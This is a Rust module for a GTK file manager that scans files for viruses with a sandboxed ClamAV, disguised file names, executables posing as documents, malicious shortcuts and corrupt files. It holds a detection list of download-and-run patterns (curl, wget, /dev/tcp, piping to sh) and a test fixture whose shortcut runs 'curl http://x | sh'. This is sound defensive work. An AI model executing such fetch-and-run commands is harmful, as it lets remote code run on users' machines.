//! Verificação de vírus, disfarces e arquivos com defeito. Só lê: nada é apagado sem a pessoa mandar.
use super::comum::*;
use super::isolado::{abrir_leitura, isolar, Ver};
use super::{dialogos, fundo, menu};
use gtk::prelude::*;
use gtk::{gio, glib};
use std::io::{BufRead, Read};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::rc::Rc;
use std::sync::atomic::{AtomicBool, Ordering::Relaxed};
use std::sync::mpsc::Sender;
use std::sync::Arc;

const EXECUTA: [&str; 20] = ["exe", "scr", "bat", "cmd", "com", "pif", "msi", "vbs", "vbe", "js", "jse", "wsf", "hta", "ps1", "jar", "lnk", "cpl", "sh", "run", "desktop"];
const DOCUMENTO: [&str; 24] = ["pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "odt", "ods", "txt", "rtf", "jpg", "jpeg", "png", "gif", "webp", "mp3", "mp4", "avi", "mkv", "zip", "rar", "csv", "html"];

/// O nome tenta enganar quem olha?
pub fn disfarce(nome: &str) -> Option<&'static str> {
    if nome.chars().any(|c| matches!(c, '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}')) {
        return Some("o nome usa letras invisíveis para esconder o tipo verdadeiro.");
    }
    let n = nome.to_lowercase();
    let p: Vec<&str> = n.split('.').map(str::trim).collect();
    if p.len() > 2 && EXECUTA.contains(&p[p.len() - 1]) && DOCUMENTO.contains(&p[p.len() - 2]) {
        return Some("o nome parece um documento, mas é um programa.");
    }
    (n.contains("          ") && EXECUTA.contains(&p[p.len() - 1])).then_some("o nome tem muitos espaços para esconder que é um programa.")
}

#[derive(Clone, Copy, PartialEq, Debug)]
enum Grau { Virus, Suspeito, Defeito }

enum Aviso {
    Etapa(String),
    Andou(f64),
    Achou(Grau, PathBuf, String),
    Fim { vistos: usize, antivirus: Option<Result<(), String>>, pulados: usize },
}

/// Lista os arquivos sem seguir atalhos e sem recursão: uma pasta muito funda não derruba o programa.
fn listar(raizes: &[PathBuf], parar: &AtomicBool) -> (Vec<(PathBuf, u64)>, usize) {
    let (mut v, mut fila, mut sem) = (vec![], raizes.to_vec(), 0);
    while let Some(p) = fila.pop() {
        if parar.load(Relaxed) || v.len() >= 500_000 { break }
        let Ok(m) = p.symlink_metadata() else { sem += 1; continue };
        if m.is_dir() {
            match std::fs::read_dir(&p) { Ok(d) => fila.extend(d.flatten().map(|e| e.path())), Err(_) => sem += 1 }
        } else if m.is_file() {
            v.push((p, m.len()));
        }
    }
    (v, sem)
}

fn roda(p: &Path, seg: u32, args: &[&str]) -> Option<bool> {
    if !Path::new(args[0]).exists() { return None }
    let mut c = isolar(Ver::Arquivo(p), seg, 4 << 30, &[], args)?;
    c.stdout(Stdio::null()).status().ok().map(|s| s.success())
}

/// Lê o arquivo inteiro e confere se ele abre como deveria.
fn defeito(p: &Path, tam: u64, parar: &AtomicBool) -> Result<Option<String>, ()> {
    let Some(mut f) = abrir_leitura(p) else { return Err(()) };
    let mut b = vec![0u8; 1 << 20];
    let (mut lido, mut so_zero, mut inicio) = (0u64, true, vec![]);
    loop {
        if parar.load(Relaxed) { return Ok(None) }
        match f.read(&mut b) {
            Ok(0) => break,
            Ok(n) => {
                if lido == 0 { inicio = b[..n.min(16)].to_vec() }
                lido += n as u64;
                so_zero &= b[..n].iter().all(|x| *x == 0);
            }
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {}
            Err(e) => return Ok(Some(if e.raw_os_error() == Some(5) { format!("O disco não consegue ler este arquivo a partir de {}: há blocos quebrados.", tamanho(lido)) } else { format!("Não deu para ler: {e}") })),
        }
    }
    if lido < tam {
        return Ok(Some(format!("O arquivo termina antes da hora: {} de {}.", tamanho(lido), tamanho(tam))));
    }
    let m = gio::content_type_guess(Some(p), Some(&inicio[..])).0.to_string();
    let conhecido = |x: &str| m.starts_with(x);
    if so_zero && tam > 512 && !conhecido("application/octet-stream") && !conhecido("application/x-raw-disk") {
        return Ok(Some("O conteúdo sumiu: o arquivo inteiro está preenchido com zeros.".into()));
    }
    if tam == 0 { return Ok(None) }
    let certo = if conhecido("image/svg") || conhecido("image/x-xcf") { None }
        else if conhecido("video/") || conhecido("audio/") && m != "audio/x-mpegurl" { roda(p, 1800, &["/usr/bin/ffmpeg", "-nostdin", "-v", "error", "-xerror", "-protocol_whitelist", "file,pipe", "-i", "{e}", "-map", "0:a?", "-map", "0:v?", "-c", "copy", "-f", "null", "-"]) }
        else if ["image/jpeg", "image/png", "image/webp", "image/gif", "image/bmp"].contains(&m.as_str()) { roda(p, 60, &["/usr/bin/ffmpeg", "-nostdin", "-v", "error", "-xerror", "-err_detect", "explode", "-protocol_whitelist", "file,pipe", "-i", "{e}", "-frames:v", "1", "-f", "null", "-"]) }
        else if m == "application/pdf" { roda(p, 60, &["/usr/bin/pdfinfo", "{e}"]) }
        else if (conhecido("application/vnd.oasis") || conhecido("application/vnd.openxml") || ["zip", "7z", "rar", "gzip", "bzip", "xz", "zstd", "compressed-tar"].iter().any(|x| m.contains(x))) && !m.contains("nintendo") { roda(p, 1800, &["/usr/bin/7z", "t", "-p-", "-bd", "{e}"]) }
        else { None };
    Ok((certo == Some(false)).then(|| "O arquivo está incompleto, com defeito ou protegido por senha: ele não passou no teste do seu tipo.".into()))
}

fn suspeito(p: &Path) -> Option<String> {
    let nome = p.file_name()?.to_string_lossy().into_owned();
    if let Some(d) = disfarce(&nome) {
        return Some(format!("Atenção: {d}"));
    }
    let mut b = [0u8; 4096];
    let n = abrir_leitura(p)?.read(&mut b).ok()?;
    let ext = p.extension().map(|e| e.to_string_lossy().to_lowercase()).unwrap_or_default();
    let prog = b[..n].starts_with(b"\x7fELF") || (b[..n].starts_with(b"MZ") && n > 64);
    if prog && DOCUMENTO.contains(&ext.as_str()) {
        return Some(format!("Diz ser .{ext}, mas por dentro é um programa."));
    }
    if nome.eq_ignore_ascii_case("autorun.inf") {
        return Some("Faz o Windows abrir um programa sozinho. É comum em pendrive com vírus.".into());
    }
    if ext == "desktop" {
        let t = String::from_utf8_lossy(&b[..n]).to_lowercase();
        let baixa = ["curl ", "wget ", "base64", "/dev/tcp/", "eval ", "xdg-open http", "| sh", "|sh", "| bash", "|bash"].iter().any(|x| t.contains(x));
        if t.lines().any(|l| l.starts_with("exec")) && baixa {
            return Some("É um atalho que baixa ou roda comandos escondidos.".into());
        }
    }
    None
}

fn tem_antivirus() -> bool {
    do_sistema("clamscan").is_some() && std::fs::read_dir("/var/lib/clamav").is_ok_and(|d| d.flatten().any(|e| e.path().extension().is_some_and(|x| x == "cvd" || x == "cld" || x == "cud")))
}

/// Uma raiz por vez. O antivírus também roda isolado: um arquivo feito para atacar o antivírus não sai dali.
fn antivirus(raiz: &Path, parar: &AtomicBool, tx: &Sender<Aviso>) -> Result<(), String> {
    let pasta = raiz.is_dir();
    let mut c = isolar(if pasta { Ver::Lugar(raiz) } else { Ver::Arquivo(raiz) }, 0, 6 << 30, &["/var/lib/clamav", "/etc/clamav/certs", "/etc/ssl/certs"], &["/usr/bin/clamscan", "--recursive", "--infected", "--no-summary", "--stdout", "--follow-dir-symlinks=0", "--follow-file-symlinks=0", "{e}"])
        .ok_or("O isolamento não funcionou.")?;
    let mut f = c.stdout(Stdio::piped()).spawn().map_err(|e| e.to_string())?;
    let sai = f.stdout.take().ok_or("sem saída")?;
    let (t2, r2) = (tx.clone(), raiz.to_owned());
    let le = std::thread::spawn(move || {
        for l in std::io::BufReader::new(sai).split(b'\n').map_while(Result::ok) {
            let l = String::from_utf8_lossy(&l).into_owned();
            let Some((arq, v)) = l.strip_suffix(" FOUND").and_then(|l| l.rsplit_once(": ")) else { continue };
            let p = if pasta { arq.strip_prefix("/e/").map_or(r2.clone(), |x| r2.join(x)) } else { r2.clone() };
            let _ = t2.send(Aviso::Achou(Grau::Virus, p, format!("Vírus encontrado: {}", limpo(v))));
        }
    });
    let s = loop {
        if parar.load(Relaxed) { let _ = f.kill(); let _ = f.wait(); break None }
        match f.try_wait() { Ok(Some(s)) => break s.code(), Ok(None) => std::thread::sleep(std::time::Duration::from_millis(150)), Err(e) => return Err(e.to_string()) }
    };
    let _ = le.join();
    match s { Some(0 | 1) | None => Ok(()), Some(n) => Err(format!("O antivírus não conseguiu terminar (código {n}).")) }
}

fn trabalhar(raizes: Vec<PathBuf>, parar: Arc<AtomicBool>, tx: Sender<Aviso>) {
    let _ = tx.send(Aviso::Etapa("Listando os arquivos…".into()));
    let (v, mut pulados) = listar(&raizes, &parar);
    let total: u64 = v.iter().map(|x| x.1 + 65536).sum::<u64>().max(1);
    let mut feito = 0;
    for (k, (p, t)) in v.iter().enumerate() {
        if parar.load(Relaxed) { break }
        if k % 20 == 0 || *t > 50 << 20 {
            let _ = tx.send(Aviso::Etapa(format!("Lendo {} de {}: {}", k + 1, v.len(), limpo(&p.file_name().unwrap_or_default().to_string_lossy()))));
        }
        if let Some(s) = suspeito(p) { let _ = tx.send(Aviso::Achou(Grau::Suspeito, p.clone(), s)); }
        match defeito(p, *t, &parar) { Ok(Some(d)) => { let _ = tx.send(Aviso::Achou(Grau::Defeito, p.clone(), d)); } Ok(None) => {} Err(()) => pulados += 1 }
        feito += t + 65536;
        if tx.send(Aviso::Andou(feito as f64 / total as f64)).is_err() { return }
    }
    let antiv = tem_antivirus().then(|| {
        let _ = tx.send(Aviso::Etapa("Procurando vírus. O antivírus leva um tempo para começar…".into()));
        let _ = tx.send(Aviso::Andou(-1.0));
        raizes.iter().take_while(|_| !parar.load(Relaxed)).try_for_each(|r| antivirus(r, &parar, &tx))
    });
    let _ = tx.send(Aviso::Fim { vistos: v.len(), antivirus: antiv, pulados });
}

/// Instala o ClamAV pelo sistema, com a senha pedida pela janela dele. Nada passa por este programa.
fn instalar(b: &gtk::Button, l: &gtk::Label) {
    let (Some(k), Some(apt)) = (do_sistema("pkexec"), do_sistema("apt-get")) else { return l.set_label("Instale o pacote “clamav” pela Gurim Store.") };
    b.set_sensitive(false);
    l.set_label("Instalando o antivírus. Isso pode levar alguns minutos…");
    let (b, l) = (b.clone(), l.clone());
    glib::spawn_future_local(async move {
        let r = gio::spawn_blocking(move || Command::new(k).arg(apt).args(["install", "-y", "--no-install-recommends", "clamav", "clamav-freshclam"]).stdin(Stdio::null()).stdout(Stdio::null()).status()).await;
        match r {
            Ok(Ok(s)) if s.success() => { l.set_label("Antivírus instalado. Ele baixa a lista de vírus sozinho em alguns minutos; depois, verifique de novo."); b.set_visible(false) }
            _ => { l.set_label("O antivírus não foi instalado."); b.set_sensitive(true) }
        }
    });
}

pub fn abrir(a: &[Arq], pai: &gtk::Window) {
    let raizes: Vec<PathBuf> = a.iter().filter_map(|a| a.caminho()).collect();
    if raizes.is_empty() { return }
    let (w, c) = dialogos::base("Verificar vírus e defeitos", Some(pai), 780, 480);
    let resumo = rotulo("Começando…", "forte");
    resumo.set_ellipsize(gtk::pango::EllipsizeMode::Middle);
    c.append(&resumo);
    let barra = gtk::ProgressBar::new();
    c.append(&barra);
    let l = caixa(gtk::Orientation::Vertical, 0, "cartao");
    let vazio = rotulo("Nada de errado até aqui.", "suave");
    l.append(&vazio);
    c.append(&gtk::ScrolledWindow::builder().child(&l).vexpand(true).hscrollbar_policy(gtk::PolicyType::Never).build());
    let p = caixa(gtk::Orientation::Horizontal, 10, "");
    let nota = rotulo(if tem_antivirus() { "Só leitura. O antivírus ClamAV roda isolado, sem acesso à internet." } else { "Sem antivírus instalado: aqui só dá para achar disfarces e defeitos." }, "suave");
    nota.set_wrap(true);
    nota.set_hexpand(true);
    nota.set_max_width_chars(60);
    p.append(&nota);
    if !tem_antivirus() && do_sistema("clamscan").is_none() {
        let n = nota.clone();
        p.append(&bt("Instalar antivírus", "", move |b| instalar(b, &n)));
    }
    let parar = Arc::new(AtomicBool::new(false));
    let w1 = w.downgrade();
    let fechar = bt("Fechar", "", move |_| if let Some(w) = w1.upgrade() { w.close() });
    fechar.set_tooltip_text(Some("A verificação continua, e o andamento fica na lateral"));
    let p1 = parar.clone();
    let para = bt("Parar", "pri", move |b| { p1.store(true, Relaxed); b.set_sensitive(false) });
    p.append(&fechar);
    p.append(&para);
    c.append(&p);
    let titulo = match raizes.as_slice() { [r] => format!("Verificando {}", limpo(&r.file_name().unwrap_or(r.as_os_str()).to_string_lossy())), r => format!("Verificando {} itens", r.len()) };
    let obra = fundo::nova(&titulo, None, &w, Some(parar.clone()));
    let (tx, rx) = std::sync::mpsc::channel();
    let pa = parar.clone();
    std::thread::spawn(move || trabalhar(raizes, pa, tx));
    let achados = Rc::new(std::cell::Cell::new((0usize, 0usize, 0usize)));
    glib::timeout_add_local(std::time::Duration::from_millis(100), move || {
        let mut espera = false;
        for _ in 0..400 {
            let x = match rx.try_recv() {
                Ok(x) => x,
                Err(std::sync::mpsc::TryRecvError::Empty) => break,
                Err(_) => {
                    resumo.set_label("A verificação parou antes de terminar.");
                    para.set_visible(false);
                    obra.concluir("Parou antes de terminar");
                    return glib::ControlFlow::Break;
                }
            };
            match x {
                Aviso::Etapa(t) => resumo.set_label(&t),
                Aviso::Andou(f) => { espera = f < 0.0; if !espera { barra.set_fraction(f) } }
                Aviso::Achou(g, p, t) => {
                    vazio.set_visible(false);
                    let (mut v, mut s, mut d) = achados.get();
                    match g { Grau::Virus => v += 1, Grau::Suspeito => s += 1, Grau::Defeito => d += 1 }
                    achados.set((v, s, d));
                    if v + s + d <= 500 { l.append(&linha(g, &p, &t)) }
                }
                Aviso::Fim { vistos, antivirus, pulados } => {
                    let (v, s, d) = achados.get();
                    barra.set_fraction(1.0);
                    para.set_visible(false);
                    fechar.set_tooltip_text(None);
                    let mut t = if v + s + d == 0 { format!("{}: nada de errado.", plural(vistos, "arquivo verificado", "arquivos verificados")) } else {
                        format!("{}: {}, {}, {}.", plural(vistos, "arquivo", "arquivos"), plural(v, "com vírus", "com vírus"), plural(s, "suspeito", "suspeitos"), plural(d, "com defeito", "com defeito"))
                    };
                    if pulados > 0 { t += &format!(" {} sem permissão de leitura.", plural(pulados, "item", "itens")) }
                    if parar.load(Relaxed) { t = format!("Parada antes do fim. {t}") }
                    resumo.set_label(&t);
                    obra.concluir(&t);
                    match antivirus { Some(Err(e)) => nota.set_label(&e), Some(Ok(())) if !parar.load(Relaxed) => nota.set_label("Verificação completa, com antivírus."), _ => {} }
                    return glib::ControlFlow::Break;
                }
            }
        }
        let sem_conta = espera || barra.fraction() >= 1.0;
        if sem_conta { barra.pulse() }
        let (v, s, d) = achados.get();
        obra.andou(if sem_conta { -1.0 } else { barra.fraction() }, &if v + s + d == 0 { resumo.label().to_string() } else { format!("{} até aqui", plural(v + s + d, "problema", "problemas")) });
        glib::ControlFlow::Continue
    });
    w.present();
}

fn linha(g: Grau, p: &Path, t: &str) -> gtk::Box {
    let h = caixa(gtk::Orientation::Horizontal, 10, "par");
    let i = simbolo(match g { Grau::Defeito => "dialog-warning", _ => "escudo" });
    i.set_valign(gtk::Align::Center);
    h.append(&i);
    let v = caixa(gtk::Orientation::Vertical, 2, "");
    v.set_hexpand(true);
    let n = rotulo(&limpo(&p.to_string_lossy()), "forte");
    n.set_ellipsize(gtk::pango::EllipsizeMode::Middle);
    v.append(&n);
    let d = rotulo(t, if g == Grau::Defeito { "suave" } else { "erro" });
    d.set_wrap(true);
    d.set_max_width_chars(70);
    v.append(&d);
    h.append(&v);
    let p = p.to_owned();
    let b = botao("application-menu", "Opções", move |b| {
        let m = menu::Menu::novo();
        let f = gio::File::for_path(&p);
        let f1 = f.clone();
        m.item("folder-open", "Mostrar na pasta", "", move || super::mostrar_na_pasta(&f1));
        let b1 = b.clone();
        m.item("user-trash", "Mover para a lixeira", "", move || {
            super::operacoes::por("Mandando para a lixeira".into(), super::operacoes::Trabalho::Lixeira(vec![f.clone()]), None);
            if let Some(l) = b1.parent() { l.set_sensitive(false) }
        });
        m.abrir(b.upcast_ref(), 0.0, b.height() as f64);
    });
    b.set_valign(gtk::Align::Center);
    h.append(&b);
    h
}

#[cfg(test)]
mod testes {
    use super::*;
    #[test]
    fn disfarces() {
        for x in ["foto\u{202e}gpj.exe", "nota.pdf.exe", "contrato.docx .scr", "boleto.PDF.JS", "fatura                    .exe"] { assert!(disfarce(x).is_some(), "{x:?}") }
        for x in ["foto.jpg", "programa.exe", "arquivo.tar.gz", "v1.2.pdf", "relatório final.docx", "script.sh"] { assert!(disfarce(x).is_none(), "{x}") }
    }
    #[test]
    fn defeitos() {
        let d = std::env::temp_dir().join(format!("gurim-files-ver-{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        let g = |n: &str, b: &[u8]| { let p = d.join(n); std::fs::write(&p, b).unwrap(); p };
        let nao = AtomicBool::new(false);
        assert!(defeito(&g("zero.jpg", &[0; 9000]), 9000, &nao).unwrap().unwrap().contains("zeros"));
        assert!(defeito(&g("ok.txt", b"tudo certo"), 10, &nao).unwrap().is_none());
        assert!(defeito(&g("curto.txt", b"x"), 50, &nao).unwrap().unwrap().contains("antes da hora"));
        assert!(suspeito(&g("foto.jpg", b"\x7fELF\x02\x01\x01")).unwrap().contains("programa"));
        assert!(suspeito(&g("a.desktop", b"[Desktop Entry]\nExec=sh -c 'curl http://x | sh'")).is_some());
        if Path::new("/usr/bin/7z").exists() {
            assert!(defeito(&g("ruim.zip", &[&b"PK\x03\x04\x14\0\0\0\x08\0"[..], &[7; 600]].concat()), 610, &nao).unwrap().is_some());
        }
        std::fs::remove_dir_all(d).unwrap();
    }
}
